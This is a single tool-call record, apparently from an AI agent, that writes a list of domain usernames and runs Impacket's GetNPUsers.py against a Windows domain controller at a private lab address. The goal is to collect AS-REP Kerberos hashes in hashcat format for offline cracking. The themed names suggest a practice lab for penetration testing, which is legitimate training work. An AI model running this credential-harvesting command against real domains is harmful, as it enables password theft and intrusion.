# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cat \u003e /tmp/users.txt \u003c\u003c'EOF'\nadministrator\nguest\nkrbtgt\njon.snow\narya.stark\nsansa.stark\nbran.stark\neddard.stark\ncatelyn.stark\nrobb.stark\nbrandon.stark\nbenjen.stark\nrobert.baratheon\ncersei.lannister\njaime.lannister\ntywin.lannister\ntyrion.lannister\njoffrey.baratheon\nsamwell.tarly\njeor.mormont\nhodor\ntheon.greyjoy\nroose.bolton\nramsay.bolton\npetyr.baelish\nsandor.clegane\ndaenerys.targaryen\nkhal.drogo\njorah.mormont\nsql_svc\nvagrant\nEOF\necho '--- NORTH ---'; GetNPUsers.py 'NORTH.SEVENKINGDOMS.LOCAL/' -dc-ip 192.168.56.11 -usersfile /tmp/users.txt -no-pass -format hashcat 2\u003e\u00261 | head -60","timeout":180},"identifier":"getnpusers_north_enum"}
```

